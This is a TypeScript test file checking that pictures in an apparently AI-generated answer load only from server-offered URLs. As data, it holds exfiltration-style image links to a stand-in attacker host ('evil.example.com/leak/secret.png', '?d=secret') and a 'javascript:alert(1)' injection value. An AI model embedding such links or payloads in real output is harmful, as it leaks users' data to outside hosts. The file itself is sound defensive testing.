import assert from 'node:assert/strict';
import { test } from 'node:test';
import { answerBlock } from './answerBlocks';
import { offeredOnly, rememberPictures } from './offeredPictures';

test('an address written into an answer is never loaded unless the server offered it', () => {
  const written = answerBlock('pictures', 'https://evil.example.com/leak/secret.png | Screen | https://evil.example.com/');
  assert.equal(offeredOnly(written), undefined);
  const cards = offeredOnly(answerBlock('cards', '# A\n@ https://evil.example.com/t.png?d=secret'));
  assert.equal(cards?.kind === 'cards' && cards.cards[0]!.picture, undefined);
});

test('pictures the server listed for an answer are shown', () => {
  rememberPictures(['https://cdn.example.com/a.png', 'javascript:alert(1)', 7]);
  rememberPictures('https://cdn.example.com/not-a-list.png');
  const block = offeredOnly(answerBlock('pictures', 'https://cdn.example.com/a.png | Screen | https://example.com/\nhttps://cdn.example.com/other.png | No | https://example.com/'));
  assert.deepEqual(block?.kind === 'pictures' && block.items.map(item => item.url), ['https://cdn.example.com/a.png']);
  const cards = offeredOnly(answerBlock('cards', '# A\n@ https://cdn.example.com/a.png'));
  assert.equal(cards?.kind === 'cards' && cards.cards[0]!.picture, 'https://cdn.example.com/a.png');
  assert.equal(offeredOnly(answerBlock('stats', 'A: 1'))?.kind, 'stats');
});
